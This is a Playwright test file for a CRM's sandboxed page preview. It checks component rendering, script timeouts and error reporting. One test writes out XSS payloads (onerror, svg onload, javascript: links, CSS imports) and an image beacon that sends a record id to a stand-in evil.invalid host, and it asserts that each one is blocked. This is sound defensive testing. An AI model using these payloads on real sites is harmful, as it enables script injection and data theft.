import {test,expect,type Page} from "@playwright/test";
import {postCommand,storageFor} from "./helpers.js";
test.use({storageState:storageFor("owner")});
let count=0;
/** Saves a private draft and opens its preview. */
async function preview(page:Page,html:string,manifest:object={}){
  const response=await postCommand(page.request,"page.create_draft",{kind:"page",title:"Runtime",slug:"runtime-"+Date.now()+"-"+ ++count,html,manifest:{kind:"page",...manifest}});
  expect(response.ok(),await response.text()).toBeTruthy();
  const {result}=await response.json() as {result:{id:string}};
  await page.goto("/admin/pages/"+result.id);
  await page.getByRole("button",{name:"Preview",exact:true}).click();
  return page.frameLocator("iframe");
}
test("runs components from modules with state, forms, SVG and timers",async({page})=>{
  const f=await preview(page,`<div id="app"></div>
<script type="module" data-module="ui/chart.js">
  import { html } from "htm/preact";
  export function Chart({values}) {
    return html\`<svg viewBox="0 0 100 40" role="img" aria-label="Chart">\${values.map((v,i)=>html\`<rect key=\${i} x=\${i*20} y=\${40-v} width="15" height=\${v} fill="#6951c6"/>\`)}</svg>\`;
  }
</script>
<script type="module" data-entry="main.js">
  import { html, render, useEffect, useState } from "htm/preact";
  import { Chart } from "./ui/chart.js";
  function App() {
    const [items,setItems]=useState(["First"]),[text,setText]=useState(""),[ticks,tick]=useState(0),[on,toggle]=useState(false);
    useEffect(()=>{const t=setInterval(()=>tick(n=>n+1),30);return ()=>clearInterval(t);},[]);
    return html\`<form onSubmit=\${e=>{e.preventDefault();setItems([...items,text]);setText("");}}>
      <label>Item <input value=\${text} onInput=\${e=>setText(e.target.value)}/></label><button>Add</button></form>
      <label><input type="checkbox" checked=\${on} onChange=\${()=>toggle(!on)}/> Show chart</label>
      <ul>\${items.map(x=>html\`<li key=\${x}>\${x} <button onClick=\${()=>setItems(items.filter(y=>y!==x))}>Remove \${x}</button></li>\`)}</ul>
      \${on&&html\`<\${Chart} values=\${[10,20,30]}/>\`}
      <p id="ticks" style=\${{fontWeight:600}}>\${ticks>2?"ticking":"waiting"}</p>
      <p id="money">\${new Intl.NumberFormat("de-DE",{style:"currency",currency:"EUR"}).format(1234.5)}</p>\`;
  }
  render(html\`<\${App}/>\`,document.getElementById("app"));
</script>`);
  await expect(f.locator("#ticks")).toHaveText("ticking",{timeout:10000});
  await f.getByLabel("Item").pressSequentially("Second one");
  await f.getByLabel("Item").press("Enter");
  await expect(f.getByRole("listitem")).toHaveCount(2);
  await expect(f.getByLabel("Item")).toHaveValue("");
  await f.getByRole("button",{name:"Remove First"}).click();
  await expect(f.getByRole("listitem")).toHaveText(/^Second one/);
  await f.getByLabel("Show chart").check();
  await expect(f.getByRole("img",{name:"Chart"}).locator("rect")).toHaveCount(3);
  expect((await f.locator("rect").first().boundingBox())!.width).toBeGreaterThan(5);
  await expect(f.locator("#ticks")).toHaveCSS("font-weight","600");
  await expect(f.locator("#money")).toHaveText(/1\.234,50\s€/);
});
test("runs React-style code and plain DOM code",async({page})=>{
  const f=await preview(page,`<div id="r"></div><table><tbody id="rows"></tbody></table><input id="q" aria-label="Filter"><div id="out"></div>
<script type="module">
  import React from "react"; import { createRoot } from "react-dom/client"; import { jsx } from "react/jsx-runtime";
  function Counter(){const [n,set]=React.useState(0);return jsx("button",{className:"t-btn",onClick:()=>set(n+1),children:"Count "+n});}
  createRoot(document.getElementById("r")).render(jsx(Counter,{}));
</script>
<script>
  const rows=document.querySelector("#rows"), names=["Ana","Ben","Cleo"];
  function draw(q=""){ rows.innerHTML=names.filter(n=>n.toLowerCase().includes(q)).map(n=>\`<tr data-name="\${n}"><td>\${n}</td></tr>\`).join(""); }
  draw();
  document.getElementById("q").addEventListener("input",e=>draw(e.target.value.toLowerCase()));
  rows.addEventListener("click",e=>{const row=e.target.closest("tr");row.classList.toggle("picked");document.getElementById("out").textContent=row.dataset.name+" "+row.classList.contains("picked")+" "+rows.children.length;});
</script>`);
  await f.getByRole("button",{name:"Count 0"}).click({timeout:10000});
  await expect(f.getByRole("button",{name:"Count 1"})).toBeVisible();
  await f.getByText("Cleo").click();
  await expect(f.locator("#out")).toHaveText("Cleo true 3");
  await f.getByLabel("Filter").fill("b");
  await expect(f.locator("#rows tr")).toHaveCount(1);
});
test("record text can't inject scripts, and nothing can leave the page",async({page})=>{
  const requests:string[]=[],dialogs:string[]=[];
  page.on("request",r=>requests.push(r.url()));
  page.on("dialog",d=>{dialogs.push(d.message());void d.dismiss();});
  const attack=`<img src=https://evil.invalid/a onerror=alert(1)><script>alert(2)</script><a href="javascript:alert(3)">link</a><svg onload=alert(4)><image href="https://evil.invalid/b"/></svg><iframe src="https://evil.invalid/c"></iframe><b style="background:url(https://evil.invalid/d)">Kept text</b><form action="https://evil.invalid/e"><button>go</button></form><link rel=stylesheet href=https://evil.invalid/f><style>@import "https://evil.invalid/g"</style>`;
  const parts=attack.match(/.{1,280}/g)!;
  for(const [i,part] of parts.entries()){
    const account=await postCommand(page.request,"account.create",{name:"Injected"+i+part});
    expect(account.ok(),await account.text()).toBeTruthy();
  }
  const f=await preview(page,`<div id="list"></div><p id="tried"></p><script>
    const {items}=await terr.query("account.list",{limit:200});
    const parts=items.filter(a=>a.name.startsWith("Injected")).sort((a,b)=>a.name<b.name?-1:1), bad=parts[0];
    document.getElementById("list").innerHTML=parts.map(a=>a.name.slice(9)).join("");
    const tries=[];
    const attempt=(name,fn)=>{try{tries.push(name+":"+fn());}catch(e){tries.push(name+":blocked");}};
    attempt("eval",()=>eval("1"));
    attempt("Function",()=>Function("return 1")());
    attempt("constructor",()=>(()=>{}).constructor("return 1")());
    attempt("async",()=>(async()=>{}).constructor("return 1")());
    attempt("string timer",()=>setTimeout("alert(1)"));
    for(const tag of ["script","iframe","object","embed","link","base","meta"]){const el=document.createElement(tag);el.setAttribute("src","https://evil.invalid/"+tag);el.setAttribute("href","https://evil.invalid/"+tag);el.textContent="alert(5)";document.body.append(el);}
    const img=document.createElement("img");img.src="https://evil.invalid/pixel?"+encodeURIComponent(bad.id);document.body.append(img);
    const st=document.createElement("style");st.textContent="body{background:url(https://evil.invalid/css)}";document.head.append(st);
    const el=document.createElement("div");el.setAttribute("onclick","alert(6)");el.style.backgroundImage="url(https://evil.invalid/style)";document.body.append(el);
    document.getElementById("tried").textContent=tries.join(" ")+" "+[typeof fetch,typeof XMLHttpRequest,typeof WebSocket,typeof RTCPeerConnection,typeof Image,typeof open,typeof localStorage].join(",");
  </script>`,{reads:["account.list"]});
  await expect(f.locator("#tried")).toHaveText("eval:blocked Function:blocked constructor:blocked async:blocked string timer:blocked "+Array(7).fill("undefined").join(","),{timeout:10000});
  await expect(f.locator("#list")).toContainText("Kept text");
  expect(await f.locator("body").evaluate(body=>({
    bad:body.querySelectorAll("main script,iframe,object,embed,link,base,meta,image").length,
    handlers:[...body.querySelectorAll("main *")].flatMap(e=>e.getAttributeNames()).filter(n=>n.startsWith("on")||["href","action"].includes(n)),
    sources:[...body.querySelectorAll("[src]")].length,css:body.innerHTML.includes("url("),
  }))).toEqual({bad:0,handlers:[],sources:0,css:false});
  await page.waitForTimeout(500);
  expect(requests.filter(u=>u.includes("evil"))).toEqual([]);
  expect(dialogs).toEqual([]);
  await expect(page.getByText("Not allowed in a page").first()).toBeVisible();
});
test("stops a runaway script and explains errors without affecting the CRM",async({page})=>{
  await preview(page,`<button id="go">Go</button><script>document.getElementById("go").onclick=()=>{while(true){}}</script>`);
  await page.frameLocator("iframe").getByRole("button",{name:"Go"}).click({timeout:10000,noWaitAfter:true});
  await expect(page.getByText("ran for too long")).toBeVisible({timeout:10000});
  await preview(page,`<script type="module">console.log("hello",{a:1}); missing.thing();</script>`);
  await expect(page.getByText('hello {"a":1}')).toBeVisible({timeout:10000});
  await expect(page.getByText(/ReferenceError/)).toBeVisible();
});
